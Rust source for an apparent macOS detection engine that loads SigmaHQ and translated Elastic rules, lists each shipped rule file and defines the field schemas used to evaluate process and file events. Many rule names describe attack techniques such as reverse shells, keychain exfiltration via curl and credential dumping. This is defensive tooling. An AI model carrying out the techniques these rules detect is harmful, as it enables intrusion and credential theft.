//! Published detection rules for macOS, evaluated in memory over one program start or one file
//! created or renamed: a process rule (`process_creation`) is asked only about a program start,
//! a file rule (`file_event`) only about a file event.
//!
//! Three sets are shipped, each a `Source`: SigmaHQ's rules, unmodified, in `rules/sigma/`, and
//! Elastic's detection rules and behaviour rules, translated mechanically into Sigma, in
//! `rules/elastic/` and `rules/elastic-behaviour/`, each set with its NOTICE, compiled into the
//! program. The source is a property of every loaded rule: a rule's name is its set and its id
//! (`sigma:<id>`, `elastic:<id>`, `elastic-behaviour:<id>`), the same in every command, and a
//! finding of a set that raises carries that name; its `Schema` says under which names an event
//! is given to its rules, and it says whether its rules state a level. Another set is
//! one more `Source`, not more code.
//!
//! What Sigma means is the evaluator's to say, `sigma-rust`'s: conditions, modifiers, case
//! folding, what an absent field or `null` means. Nothing here re-implements it; the tests below
//! pin how it behaves on the shipped rules where the specification leaves room. What is ours is
//! small: which field each part of an event is, which rules this level can evaluate, and naming
//! the ones it cannot, so none is skipped silently and none is counted among the rules that
//! watch when it does not.
//!
//! Nothing is stored and nothing is printed here.

use serde_norway::Value;
use std::borrow::Cow;
use std::collections::{BTreeMap, BTreeSet, HashMap};

/// Where SigmaHQ's rules come from, and the commit they were copied at.
pub const SOURCE: &str = "https://github.com/SigmaHQ/sigma";
pub const COMMIT: &str = "7e5653f48a85fd2e12f79f2ead7451776e49dce0";
pub const COMMIT_DATE: &str = "2026-12-22";
pub const LICENCE: &str = "DRL-1.1";
/// The folder they are in, relative to the repository; a rule's `file` is relative to it.
pub const FOLDER: &str = "rules/sigma";

macro_rules! shipped {
    ($folder:literal; $($path:literal,)*) => {
        &[$(($path, include_str!(concat!("../", $folder, "/", $path))),)*]
    };
}

/// Every shipped SigmaHQ rule: its path under `FOLDER` and its text. A test holds this list to
/// the folder, so a file added there and not here fails it.
pub const SHIPPED: &[(&str, &str)] = shipped![
    "rules/sigma";
    "rules-emerging-threats/2025/Malware/Atomic-MacOS-Stealer/file_event_macos_malware_amos_persistence.yml",
    "rules-emerging-threats/2025/Malware/Atomic-MacOS-Stealer/proc_creation_macos_malware_amos_curl_post.yml",
    "rules-emerging-threats/2026/Malware/Axios-NPM-Compromise/file_event_macos_axios_npm_compromise_indicators.yml",
    "rules-emerging-threats/2026/Malware/Axios-NPM-Compromise/proc_creation_macos_axios_npm_compromise_indicators.yml",
    "rules-threat-hunting/macos/file/file_event/file_event_macos_python_path_configuration_files.yml",
    "rules-threat-hunting/macos/process_creation/proc_creation_macos_pbpaste_execution.yml",
    "rules/macos/file_event/file_event_macos_emond_launch_daemon.yml",
    "rules/macos/file_event/file_event_macos_susp_startup_item_created.yml",
    "rules/macos/process_creation/proc_creation_macos_applescript.yml",
    "rules/macos/process_creation/proc_creation_macos_base64_decode.yml",
    "rules/macos/process_creation/proc_creation_macos_binary_padding.yml",
    "rules/macos/process_creation/proc_creation_macos_change_file_time_attr.yml",
    "rules/macos/process_creation/proc_creation_macos_chflags_hidden_flag.yml",
    "rules/macos/process_creation/proc_creation_macos_clear_system_logs.yml",
    "rules/macos/process_creation/proc_creation_macos_clipboard_access_via_osascript.yml",
    "rules/macos/process_creation/proc_creation_macos_create_account.yml",
    "rules/macos/process_creation/proc_creation_macos_create_hidden_account.yml",
    "rules/macos/process_creation/proc_creation_macos_creds_from_keychain.yml",
    "rules/macos/process_creation/proc_creation_macos_csrutil_disable.yml",
    "rules/macos/process_creation/proc_creation_macos_csrutil_status.yml",
    "rules/macos/process_creation/proc_creation_macos_disable_security_tools.yml",
    "rules/macos/process_creation/proc_creation_macos_dscl_add_user_to_admin_group.yml",
    "rules/macos/process_creation/proc_creation_macos_dseditgroup_add_to_admin_group.yml",
    "rules/macos/process_creation/proc_creation_macos_dsenableroot_enable_root_account.yml",
    "rules/macos/process_creation/proc_creation_macos_file_and_directory_discovery.yml",
    "rules/macos/process_creation/proc_creation_macos_find_cred_in_files.yml",
    "rules/macos/process_creation/proc_creation_macos_gui_input_capture.yml",
    "rules/macos/process_creation/proc_creation_macos_hdiutil_create.yml",
    "rules/macos/process_creation/proc_creation_macos_hdiutil_mount.yml",
    "rules/macos/process_creation/proc_creation_macos_installer_susp_child_process.yml",
    "rules/macos/process_creation/proc_creation_macos_ioreg_discovery.yml",
    "rules/macos/process_creation/proc_creation_macos_jamf_susp_child.yml",
    "rules/macos/process_creation/proc_creation_macos_jamf_usage.yml",
    "rules/macos/process_creation/proc_creation_macos_jxa_in_memory_execution.yml",
    "rules/macos/process_creation/proc_creation_macos_launchctl_execution.yml",
    "rules/macos/process_creation/proc_creation_macos_local_account.yml",
    "rules/macos/process_creation/proc_creation_macos_local_groups.yml",
    "rules/macos/process_creation/proc_creation_macos_network_service_scanning.yml",
    "rules/macos/process_creation/proc_creation_macos_network_sniffing.yml",
    "rules/macos/process_creation/proc_creation_macos_nscurl_usage.yml",
    "rules/macos/process_creation/proc_creation_macos_office_susp_child_processes.yml",
    "rules/macos/process_creation/proc_creation_macos_osacompile_runonly_execution.yml",
    "rules/macos/process_creation/proc_creation_macos_payload_decoded_and_decrypted.yml",
    "rules/macos/process_creation/proc_creation_macos_persistence_via_plistbuddy.yml",
    "rules/macos/process_creation/proc_creation_macos_remote_access_tools_meshagent_arguments.yml",
    "rules/macos/process_creation/proc_creation_macos_remote_access_tools_renamed_meshagent_execution.yml",
    "rules/macos/process_creation/proc_creation_macos_remote_access_tools_teamviewer_incoming_connection.yml",
    "rules/macos/process_creation/proc_creation_macos_remote_system_discovery.yml",
    "rules/macos/process_creation/proc_creation_macos_schedule_task_job_cron.yml",
    "rules/macos/process_creation/proc_creation_macos_screencapture.yml",
    "rules/macos/process_creation/proc_creation_macos_security_software_discovery.yml",
    "rules/macos/process_creation/proc_creation_macos_space_after_filename.yml",
    "rules/macos/process_creation/proc_creation_macos_split_file_into_pieces.yml",
    "rules/macos/process_creation/proc_creation_macos_susp_browser_child_process.yml",
    "rules/macos/process_creation/proc_creation_macos_susp_execution_macos_script_editor.yml",
    "rules/macos/process_creation/proc_creation_macos_susp_find_execution.yml",
    "rules/macos/process_creation/proc_creation_macos_susp_histfile_operations.yml",
    "rules/macos/process_creation/proc_creation_macos_susp_in_memory_download_and_compile.yml",
    "rules/macos/process_creation/proc_creation_macos_susp_macos_firmware_activity.yml",
    "rules/macos/process_creation/proc_creation_macos_susp_system_network_discovery.yml",
    "rules/macos/process_creation/proc_creation_macos_suspicious_applet_behaviour.yml",
    "rules/macos/process_creation/proc_creation_macos_swvers_discovery.yml",
    "rules/macos/process_creation/proc_creation_macos_sysadminctl_add_user_to_admin_group.yml",
    "rules/macos/process_creation/proc_creation_macos_sysadminctl_enable_guest_account.yml",
    "rules/macos/process_creation/proc_creation_macos_sysctl_discovery.yml",
    "rules/macos/process_creation/proc_creation_macos_system_network_connections_discovery.yml",
    "rules/macos/process_creation/proc_creation_macos_system_profiler_discovery.yml",
    "rules/macos/process_creation/proc_creation_macos_system_shutdown_reboot.yml",
    "rules/macos/process_creation/proc_creation_macos_tail_base64_decode_from_image.yml",
    "rules/macos/process_creation/proc_creation_macos_tmutil_delete_backup.yml",
    "rules/macos/process_creation/proc_creation_macos_tmutil_disable_backup.yml",
    "rules/macos/process_creation/proc_creation_macos_tmutil_exclude_file_from_backup.yml",
    "rules/macos/process_creation/proc_creation_macos_wizardupdate_malware_infection.yml",
    "rules/macos/process_creation/proc_creation_macos_xattr_gatekeeper_bypass.yml",
    "rules/macos/process_creation/proc_creation_macos_xcsset_malware_infection.yml",
];

/// Elastic's detection rules for macOS, translated into Sigma: each file's path under
/// `rules/elastic`, which keeps the upstream folder, and its text. A test holds this list to the
/// folder and every file to `rules/elastic/SHA256SUMS`.
pub const ELASTIC_SHIPPED: &[(&str, &str)] = shipped![
    "rules/elastic";
    "cross-platform/command_and_control_curl_wget_spawn_via_nodejs_parent.yml",
    "cross-platform/command_and_control_devtunnel_host_execution.yml",
    "cross-platform/command_and_control_google_drive_malicious_file_download.yml",
    "cross-platform/command_and_control_kubectl_networking_modification.yml",
    "cross-platform/command_and_control_network_connection_to_oast_domain.yml",
    "cross-platform/command_and_control_tunnel_qemu.yml",
    "cross-platform/command_and_control_tunneling_via_tailscaled.yml",
    "cross-platform/credential_access_cookies_chromium_browsers_debugging.yml",
    "cross-platform/credential_access_genai_process_sensitive_file_access.yml",
    "cross-platform/credential_access_gitleaks_execution.yml",
    "cross-platform/credential_access_suspicious_instance_metadata_service_api_cli.yml",
    "cross-platform/credential_access_trufflehog_execution.yml",
    "cross-platform/defense_evasion_aws_audit_and_security_service_tampering_via_cli.yml",
    "cross-platform/defense_evasion_data_encrypted_via_openssl.yml",
    "cross-platform/defense_evasion_deletion_of_bash_command_line_history.yml",
    "cross-platform/defense_evasion_elastic_agent_service_terminated.yml",
    "cross-platform/defense_evasion_encoding_rot13_python_script.yml",
    "cross-platform/defense_evasion_genai_cli_unsafe_permission_bypass.yml",
    "cross-platform/defense_evasion_genai_process_compiling_executables.yml",
    "cross-platform/defense_evasion_genai_process_encoding_prior_to_network_activity.yml",
    "cross-platform/defense_evasion_potential_kubectl_impersonation.yml",
    "cross-platform/defense_evasion_potential_kubectl_masquerading.yml",
    "cross-platform/defense_evasion_processes_with_trailing_spaces.yml",
    "cross-platform/defense_evasion_timestomp_touch.yml",
    "cross-platform/discovery_kubectl_permission_discovery.yml",
    "cross-platform/discovery_kubectl_secrets_all_namespaces.yml",
    "cross-platform/discovery_virtual_machine_fingerprinting_grep.yml",
    "cross-platform/execution_git_exploit_cve_2025_48384.yml",
    "cross-platform/execution_kubernetes_direct_api_request_via_curl_or_wget.yml",
    "cross-platform/execution_nodejs_pre_or_post_install_script_execution.yml",
    "cross-platform/execution_openclaw_agent_child_process.yml",
    "cross-platform/execution_privileged_container_creation_with_host_reference.yml",
    "cross-platform/execution_prompt_injection_coercing_shell_execution.yml",
    "cross-platform/execution_register_github_actions_runner.yml",
    "cross-platform/execution_revershell_via_shell_cmd.yml",
    "cross-platform/execution_suspicious_java_netcon_childproc.yml",
    "cross-platform/execution_suspicious_process_execution_by_zoom.yml",
    "cross-platform/initial_access_execution_susp_react_serv_child.yml",
    "cross-platform/initial_access_java_hotspot_error_log_creation.yml",
    "cross-platform/initial_access_ollama_api_external_access.yml",
    "cross-platform/initial_access_papercut_java_class_file.yml",
    "cross-platform/privilege_escalation_echo_nopasswd_sudoers.yml",
    "cross-platform/privilege_escalation_setuid_setgid_bit_set_via_chmod.yml",
    "cross-platform/privilege_escalation_sudoers_file_mod.yml",
    "cross-platform/privilege_escalation_trap_execution.yml",
    "macos/collection_pbpaste_execution_via_unusual_parent.yml",
    "macos/command_and_control_dns_over_https_via_unsigned_or_untrusted_binary.yml",
    "macos/command_and_control_etherhiding_c2_via_blockchain_rpc_request.yml",
    "macos/command_and_control_perl_outbound_network_connection.yml",
    "macos/command_and_control_ssh_reverse_or_dynamic_tunnel.yml",
    "macos/command_and_control_suspicious_curl_to_google_app_script.yml",
    "macos/command_and_control_tor_process_execution.yml",
    "macos/credential_access_credentials_keychains.yml",
    "macos/credential_access_dumping_hashes_bi_cmds.yml",
    "macos/credential_access_dumping_keychain_security.yml",
    "macos/credential_access_high_volume_of_pbpaste.yml",
    "macos/credential_access_kerberosdump_kcc.yml",
    "macos/credential_access_keychain_pwd_retrieval_security_cmd.yml",
    "macos/credential_access_mitm_localhost_webproxy.yml",
    "macos/credential_access_promt_for_pwd_via_osascript.yml",
    "macos/credential_access_systemkey_dumping.yml",
    "macos/defense_evasion_apple_softupdates_modification.yml",
    "macos/defense_evasion_attempt_del_quarantine_attrib.yml",
    "macos/defense_evasion_attempt_to_disable_gatekeeper.yml",
    "macos/defense_evasion_gatekeeper_override_and_execution.yml",
    "macos/defense_evasion_install_root_certificate.yml",
    "macos/defense_evasion_modify_environment_launchctl.yml",
    "macos/defense_evasion_privacy_controls_tcc_database_modification.yml",
    "macos/defense_evasion_privilege_escalation_privacy_pref_sshd_fulldiskaccess.yml",
    "macos/defense_evasion_safari_config_change.yml",
    "macos/defense_evasion_sandboxed_office_app_suspicious_zip_file.yml",
    "macos/defense_evasion_security_software_unload_via_launchctl.yml",
    "macos/discovery_external_ip_address_discovery_via_curl.yml",
    "macos/discovery_suspicious_sip_check.yml",
    "macos/discovery_users_domain_built_in_commands.yml",
    "macos/execution_defense_evasion_electron_app_childproc_node_js.yml",
    "macos/execution_homebrew_cask_suspicious_hook_child_process.yml",
    "macos/execution_initial_access_suspicious_browser_childproc.yml",
    "macos/execution_installer_package_spawned_network_event.yml",
    "macos/execution_script_via_automator_workflows.yml",
    "macos/execution_scripting_osascript_exec_followed_by_netcon.yml",
    "macos/execution_shell_execution_via_apple_scripting.yml",
    "macos/initial_access_suspicious_mac_ms_office_child_process.yml",
    "macos/lateral_movement_credential_access_kerberos_bifrostconsole.yml",
    "macos/lateral_movement_mounting_smb_share.yml",
    "macos/lateral_movement_remote_ssh_login_enabled.yml",
    "macos/lateral_movement_suspicious_curl_to_jamf_endpoint.yml",
    "macos/lateral_movement_vpn_connection_attempt.yml",
    "macos/persistence_account_creation_hide_at_logon.yml",
    "macos/persistence_apple_mail_rule_modification.yml",
    "macos/persistence_creation_hidden_login_item_osascript.yml",
    "macos/persistence_crontab_creation.yml",
    "macos/persistence_curl_execution_via_shell_profile.yml",
    "macos/persistence_defense_evasion_hidden_launch_agent_deamon_logonitem_process.yml",
    "macos/persistence_enable_root_account.yml",
    "macos/persistence_finder_sync_plugin_pluginkit.yml",
    "macos/persistence_folder_action_scripts_runtime.yml",
    "macos/persistence_guest_account_enabled_via_command_line.yml",
    "macos/persistence_hidden_plist_filename.yml",
    "macos/persistence_local_account_creation_via_sysadminctl.yml",
    "macos/persistence_login_logout_hooks_defaults.yml",
    "macos/persistence_loginwindow_plist_modification.yml",
    "macos/persistence_manual_chromium_extension_loading.yml",
    "macos/persistence_screensaver_engine_unexpected_child_process.yml",
    "macos/persistence_startup_item_plist_creation.yml",
    "macos/persistence_suspicious_file_creation_via_pkg_install_script.yml",
    "macos/persistence_suspicious_launch_agent_or_launch_daemon.yml",
    "macos/privilege_escalation_applescript_with_admin_privs.yml",
    "macos/privilege_escalation_explicit_creds_via_scripting.yml",
    "macos/privilege_escalation_local_user_added_to_admin.yml",
];

/// Elastic's behaviour rules for macOS, translated into Sigma: each file's path under
/// `rules/elastic-behaviour`, which keeps the upstream folder under `behavior/rules/`, and its
/// text. A test holds this list to the folder and every file to
/// `rules/elastic-behaviour/SHA256SUMS`.
pub const ELASTIC_BEHAVIOUR_SHIPPED: &[(&str, &str)] = shipped![
    "rules/elastic-behaviour";
    "macos/collection_data_encrypted_and_archived.yml",
    "macos/collection_sensitive_file_copy_via_ditto.yml",
    "macos/collection_suspicious_archive_creation_via_ditto.yml",
    "macos/command_and_control_curl_download_and_osascript_payload_execution_via_node.yml",
    "macos/command_and_control_curl_execution_via_automator_application.yml",
    "macos/command_and_control_curl_execution_via_env_binary.yml",
    "macos/command_and_control_curl_local_file_read_or_write_via_osascript.yml",
    "macos/command_and_control_curl_to_telegram_api.yml",
    "macos/command_and_control_egress_network_connection_from_node.js_descendant.yml",
    "macos/command_and_control_malicious_homebrew_initial_access.yml",
    "macos/command_and_control_osascript_download_cradle_spawned.yml",
    "macos/command_and_control_potential_payload_download_via_applescript_applet.yml",
    "macos/command_and_control_potential_xcsset_malware_infection.yml",
    "macos/command_and_control_python_outbound_network_connection_over_ftp.yml",
    "macos/command_and_control_shlayer_malware_infection.yml",
    "macos/command_and_control_suspicious_curl_to_oast_domain.yml",
    "macos/command_and_control_suspicious_curl_user_agent.yml",
    "macos/command_and_control_suspicious_network_connection_to_gmail_via_nodejs.yml",
    "macos/command_and_control_suspicious_vscode_extension_child_process.yml",
    "macos/command_and_control_url_as_argument_to_python_script_and_immediate_network_connection.yml",
    "macos/credential_access_bun_script_attempted_to_access_imds_metadata.yml",
    "macos/credential_access_crypto_wallet_file_access_via_commandline.yml",
    "macos/credential_access_dumping_account_hashes_via_built_in_commands.yml",
    "macos/credential_access_keychain_credential_files_collected_via_archive_utility.yml",
    "macos/credential_access_potential_access_to_kerberos_cached_credentials.yml",
    "macos/credential_access_potential_cloud_credential_harvesting_via_bun.yml",
    "macos/credential_access_potential_credential_harvesting_via_python.yml",
    "macos/credential_access_suspicious_trufflehog_execution_via_nodejs.yml",
    "macos/credential_access_systemkey_access_via_command_line.yml",
    "macos/credential_access_user_keychain_copied_via_script_interpreter.yml",
    "macos/credential_access_user_keychain_copied_via_shell_interpreter.yml",
    "macos/credential_access_user_keychain_copied_via_suspicious_parent.yml",
    "macos/credential_access_web_browsers_password_access_via_command_line.yml",
    "macos/defense_evasion_applescript_decoded_via_base64.yml",
    "macos/defense_evasion_decoded_or_decrypted_payload_written_to_suspicious_directory.yml",
    "macos/defense_evasion_decoy_file_open_via_preview_app.yml",
    "macos/defense_evasion_diagnostic:_file_hidden_via_chflags.yml",
    "macos/defense_evasion_dylib_load_via_ssh_keygen.yml",
    "macos/defense_evasion_elastic_endpoint_security_kernel_extension_unload.yml",
    "macos/defense_evasion_execution_of_a_file_dropped_by_openssl.yml",
    "macos/defense_evasion_execution_of_non_executable_file_via_shell.yml",
    "macos/defense_evasion_file_hidden_via_chflags.yml",
    "macos/defense_evasion_file_hidden_via_setfile.yml",
    "macos/defense_evasion_killall_execution_via_python.yml",
    "macos/defense_evasion_launchpad_hijack.yml",
    "macos/defense_evasion_malicious_ledger_live_execution.yml",
    "macos/defense_evasion_modification_of_safari_settings_via_defaults_command.yml",
    "macos/defense_evasion_multi_layered_deobfuscation_via_unusual_parent.yml",
    "macos/defense_evasion_network_file_unzipped_via_unsigned_or_untrusted_binary.yml",
    "macos/defense_evasion_operating_system_security_updates_disabled.yml",
    "macos/defense_evasion_payload_decoded_and_decrypted_via_built_in_utilities.yml",
    "macos/defense_evasion_potential_masquerading_as_system_binary.yml",
    "macos/defense_evasion_potential_privacy_control_bypass_via_localhost_secure_copy.yml",
    "macos/defense_evasion_potential_tcc_bypass_via_electron_web_inspector_api.yml",
    "macos/defense_evasion_quarantine_attribute_removal_via_textedit.yml",
    "macos/defense_evasion_quarantine_cleared_via_xattr_followed_by_ad_hoc_codesign.yml",
    "macos/defense_evasion_reading_or_modifying_downloaded_files_database_via_sqlite_utility.yml",
    "macos/defense_evasion_suspicious_crypto_wallet_process_termination.yml",
    "macos/defense_evasion_suspicious_dmg_file_creation_in_tmp_directory.yml",
    "macos/defense_evasion_suspicious_openssl_execution_via_macos_application.yml",
    "macos/defense_evasion_suspicious_stop_of_tccd_via_launchctl.yml",
    "macos/defense_evasion_suspicious_unload_of_elastic_agent_via_launchctl.yml",
    "macos/defense_evasion_tccutil_reset_via_suspicious_binary.yml",
    "macos/defense_evasion_terminal_closed_with_pkill_or_killall.yml",
    "macos/defense_evasion_terminal_window_hidden_or_closed_via_osascript.yml",
    "macos/execution_background_process_execution_via_shell.yml",
    "macos/execution_cocoa_applet_binary_execution.yml",
    "macos/execution_command_execution_via_screen_session.yml",
    "macos/execution_curl_output_piped_to_osascript.yml",
    "macos/execution_cursor_arbitrary_code_execution_via_php.yml",
    "macos/execution_disown_execution_via_shell_command_from_volume_mount.yml",
    "macos/execution_dscl_execution_via_osascript.yml",
    "macos/execution_execution_of_javascript_payload_via_osascript.yml",
    "macos/execution_execution_of_javascript_payload_via_python.yml",
    "macos/execution_execution_via_electron_child_process_node.js_module.yml",
    "macos/execution_hidden_folder_or_file_access_in_tmp_via_python.yml",
    "macos/execution_initial_access_discovery_via_applet_executable.yml",
    "macos/execution_initial_access_via_audio_unit_plug_in.yml",
    "macos/execution_macos_interactive_shell_spawned_via_hidden_process.yml",
    "macos/execution_nodejs_javascript_execution_via_osascript.yml",
    "macos/execution_osascript_execution_via_piped_applescript.yml",
    "macos/execution_payload_piped_to_script_interpreter.yml",
    "macos/execution_potential_decoy_document_via_open.yml",
    "macos/execution_potential_python_reverse_shell.yml",
    "macos/execution_potential_reverse_shell_activity_via_terminal.yml",
    "macos/execution_powershell_encoded_command.yml",
    "macos/execution_powershell_outbound_network_connection.yml",
    "macos/execution_shell_command_curl_execution_via_osascript.yml",
    "macos/execution_shell_script_execution_from_abnormal_volume_mount_path.yml",
    "macos/execution_suspicious_apple_script_execution.yml",
    "macos/execution_suspicious_audio_unit_plug_in_file_access.yml",
    "macos/execution_suspicious_automator_workflows_execution.yml",
    "macos/execution_suspicious_child_process_of_expect.yml",
    "macos/execution_suspicious_curl_execution_via_automator_workflow.yml",
    "macos/execution_suspicious_dscl_auth_validation.yml",
    "macos/execution_suspicious_electron_command_execution.yml",
    "macos/execution_suspicious_elevated_command_execution.yml",
    "macos/execution_suspicious_installer_remote_plugin_service_child_process.yml",
    "macos/execution_suspicious_interactive_shell_execution.yml",
    "macos/execution_suspicious_powershell_child_process.yml",
    "macos/execution_suspicious_python_package_child_process_execution.yml",
    "macos/execution_suspicious_remote_javascript_evaluation_via_nodejs.yml",
    "macos/execution_suspicious_terminal_child_process_execution.yml",
    "macos/execution_suspicious_unsigned_application_execution_via_shell.yml",
    "macos/execution_suspicious_xpc_service_child_process.yml",
    "macos/execution_tclsh_execution_followed_by_immediate_network_connection.yml",
    "macos/execution_temporary_binary_execution_via_osascript.yml",
    "macos/execution_unsigned_or_untrusted_application_launch_via_xpc.yml",
    "macos/execution_untrusted_or_unsigned_binary_execution_via_osascript.yml",
    "macos/execution_user_discovery_command_execution_from_volume_mount.yml",
    "macos/execution_volume_muted_via_osascript.yml",
    "macos/execution_vscode_extension_install_via_uri_handler.yml",
    "macos/exfiltration_potential_data_exfiltration_via_curl.yml",
    "macos/exfiltration_user_keychain_exfiltration_via_curl.yml",
    "macos/initial_access_bun_runtime_dropped_and_executed_via_node.js.yml",
    "macos/initial_access_potential_execution_via_vs_code_tasks.yml",
    "macos/initial_access_shell_or_suspicious_process_spawned_by_ray_worker.yml",
    "macos/initial_access_suspicious_execution_via_script_editor.yml",
    "macos/lateral_movement_potential_kerberos_attack_via_bifrost.yml",
    "macos/persistence_at_job_creation_or_modification_via_shell_command.yml",
    "macos/persistence_cron_tab_creation_or_modification_via_shell_command.yml",
    "macos/persistence_default_application_hijacking.yml",
    "macos/persistence_new_system_kext_file_and_immediate_load_via_kextload.yml",
    "macos/persistence_persistence_via_a_masqueraded_plist_filename.yml",
    "macos/persistence_potential_persistence_via_emond.yml",
    "macos/persistence_unexpected_child_process_of_macos_screensaver_engine.yml",
    "macos/privilege_escalation_potential_privilege_escalation_via_root_crontab_file_modification.yml",
    "macos/privilege_escalation_potential_privilege_escalation_via_tcc_bypass_with_fake_tcc.db.yml",
    "macos/privilege_escalation_potential_sip_bypass_via_the_shoveservice.yml",
    "macos/privilege_escalation_suspicious_privilegedhelpertool_activity.yml",
];

/// One program start: the event level's, `crate::events::ProcessStart`, read from
/// `eslogger`'s `exec`. Which field each of its parts is, and why, is in
/// `crate::events::SIGMA_FIELDS` and `crate::events::ECS_FIELDS`, beside where the line is read. A
/// file created or renamed is `crate::events::FileEvent`, read from `create` and `rename`, its
/// fields `crate::events::FILE_SIGMA_FIELDS` and `crate::events::FILE_ECS_FIELDS`.
pub use crate::events::{FileEvent, ProcessStart};

#[cfg(feature = "rule-profile")]
mod profile;
pub mod unknown;
use unknown::{Answer, Sides, Unknown};

/// The kinds of event a rule's logsource must name for this level to evaluate it: Sigma's
/// `process_creation` for a program start, `file_event` for a file created or renamed,
/// `network_connection` for a connection.
pub const CATEGORY: &str = "process_creation";
pub const FILE_CATEGORY: &str = "file_event";
pub const CONNECTION_CATEGORY: &str = "network_connection";

/// The kind of event a rule is about, by its logsource category. A program start is asked
/// only of process rules, a file event only of file rules.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Kind {
    Process,
    File,
    Connection,
}

impl Kind {
    const ALL: [Kind; 3] = [Kind::Process, Kind::File, Kind::Connection];

    fn of(category: &str) -> Option<Kind> {
        match category {
            CATEGORY => Some(Kind::Process),
            FILE_CATEGORY => Some(Kind::File),
            CONNECTION_CATEGORY => Some(Kind::Connection),
            _ => None,
        }
    }

    pub fn category(self) -> &'static str {
        match self {
            Kind::Process => CATEGORY,
            Kind::File => FILE_CATEGORY,
            Kind::Connection => CONNECTION_CATEGORY,
        }
    }

    fn index(self) -> usize {
        match self {
            Kind::Process => 0,
            Kind::File => 1,
            Kind::Connection => 2,
        }
    }
}

/// Sigma's names for what a program start gives, and how each is taken from it, and the same
/// for a file event, under SigmaHQ's taxonomy.
pub use crate::events::FILE_SIGMA_FIELDS as FILE_FIELDS;
pub use crate::events::SIGMA_FIELDS as FIELDS;

/// How the rules of a set name the parts of an event, and what is done to an event before
/// they are asked about it. A field a rule names that its schema does not give is one this
/// level does not have: the rule is placed as evaluated in part or not at all, the field named.
pub struct Schema {
    /// The names a program start's parts are given under, and how each is taken.
    pub process: &'static [(&'static str, crate::events::Take)],
    /// The same for a file event.
    pub file: &'static [(&'static str, crate::events::FileTake)],
    /// The same for a connection; none where the set has no rule about one yet.
    pub connection: &'static [(&'static str, crate::events::FileTake)],
    /// The fields whose value is a number, given to the evaluator as one, so that a rule can
    /// compare it.
    pub numbers: &'static [&'static str],
    /// The fields whose value is `true` or `false`, given to the evaluator as a boolean, which a
    /// rule's `false` and `'false'` alike match.
    pub booleans: &'static [&'static str],
    /// Whether a file under one of macOS's links into `/private` is also given under its short
    /// name, as a second event (`FileEvent::names`). A rule matches the event when it matches
    /// either.
    pub links: bool,
    /// When set, every text is given again, folded one character at a time as the evaluator
    /// folds, under this prefix and its name: the field a translated regular expression that
    /// ignores case reads, since Sigma's `re` keeps case.
    pub folded: Option<&'static str>,
    /// The fields only a collector that keeps one of `crate::events::KEEPS` fills, by kind,
    /// name and what fills it (`crate::events::ECS_KEPT`).
    pub kept: &'static [(Kind, &'static str, crate::events::Keeps)],
}

impl Schema {
    /// The names of a file event's parts or a connection's, both given as a `FileEvent`.
    pub fn acted(&self, kind: Kind) -> &'static [(&'static str, crate::events::FileTake)] {
        match kind {
            Kind::Connection => self.connection,
            Kind::Process | Kind::File => self.file,
        }
    }
}

/// SigmaHQ's taxonomy, as `docs/event-level.md` maps it. A path in `/private` is given under
/// its short name too, since rule authors write `/tmp/...` and Endpoint Security gives the path
/// it resolved.
pub static SIGMA_TAXONOMY: Schema = Schema {
    process: &FIELDS,
    file: &FILE_FIELDS,
    connection: &[],
    numbers: &[],
    booleans: &["item.legacy", "success"],
    links: true,
    folded: None,
    kept: &crate::events::SIGMA_KEPT,
};

/// The Elastic Common Schema's names, as Elastic's own rules for macOS read them and as the
/// translation of those rules was proven: on events built exactly this way, with no second name
/// for a path in `/private` and every text given folded too.
pub static ECS: Schema = Schema {
    process: &crate::events::ECS_FIELDS,
    file: &crate::events::FILE_ECS_FIELDS,
    connection: &crate::events::CONNECTION_ECS_FIELDS,
    numbers: &[
        "process.args_count",
        "process.parent.args_count",
        "destination.port",
        "source.port",
    ],
    booleans: &[
        "process.code_signature.exists",
        "process.code_signature.trusted",
        "process.parent.code_signature.exists",
        "process.parent.code_signature.trusted",
    ],
    links: false,
    folded: Some("immunity.folded."),
    kept: &crate::events::ECS_KEPT,
};

/// A published rule set this build carries. Every loaded rule knows its source; what tells one
/// set from another is here, as data.
pub struct Source {
    /// The set's name for a machine: the part of a rule's name before `:` and the rule's id.
    pub name: &'static str,
    /// Who publishes the set, for a person.
    pub publisher: &'static str,
    /// The set's name in words, as a finding says to a person where its rule came from.
    pub set: &'static str,
    /// The repository, and the commit the rules were taken at.
    pub url: &'static str,
    pub commit: &'static str,
    /// The commit's date, where it is recorded.
    pub commit_date: Option<&'static str>,
    /// The licence the rule files carry, by its SPDX identifier.
    pub licence: &'static str,
    /// The same licence by its name in words.
    pub licence_name: &'static str,
    /// The folder the shipped files are in, relative to the repository, with their NOTICE.
    pub folder: &'static str,
    /// Every rule file shipped: its path under `folder` and its text.
    pub files: &'static [(&'static str, &'static str)],
    /// How its rules name the parts of an event.
    pub schema: &'static Schema,
    /// For a set translated into Sigma, the shape the translator writes. `None` for a set
    /// published in Sigma.
    pub translation: Option<Translation>,
    /// For a translated set, the upstream rules that were not taken, after a header line, one
    /// a line, separated by tabs: the upstream file's path under its `rules/` folder, the rule's
    /// id, its name, its severity, the reason and the translation's detail.
    pub not_taken: Option<&'static str>,
    /// Whether its rules state a level. Elastic's behaviour rules state none: Elastic's sensor
    /// sets an alert's severity when it runs and does not publish which a rule gets. A rule of
    /// such a set is read without a level, and one that states a level is not read; a rule of
    /// any other set is not read without one. The core gives no rule a level of its own.
    pub states_levels: bool,
}

/// The shape of a file a translator writes: a file of a translated set is read only when it has
/// that shape, so a key the translator does not write, such as a level the set does not state,
/// is refused rather than ignored. The lists are taken from the shipped files.
#[derive(Clone, Copy)]
pub struct Translation {
    /// The key of the block in which the translation records each rule's upstream identity and
    /// the alternatives of the upstream rule it left out (`in_part_missing_fields`).
    pub record: &'static str,
    /// The keys a file may have at its top; a file may leave out one the translator writes only
    /// for some rules, and has no other.
    pub keys: &'static [&'static str],
    /// The keys of the record: every one present, and no other.
    pub record_keys: &'static [&'static str],
}

impl std::fmt::Debug for Source {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(self.name)
    }
}

/// SigmaHQ's rules for macOS, unmodified.
pub static SIGMAHQ: Source = Source {
    name: "sigma",
    publisher: "SigmaHQ",
    set: "SigmaHQ's rule set",
    url: SOURCE,
    commit: COMMIT,
    commit_date: Some(COMMIT_DATE),
    licence: LICENCE,
    licence_name: "Detection Rule License 1.1",
    folder: FOLDER,
    files: SHIPPED,
    schema: &SIGMA_TAXONOMY,
    translation: None,
    not_taken: None,
    states_levels: true,
};

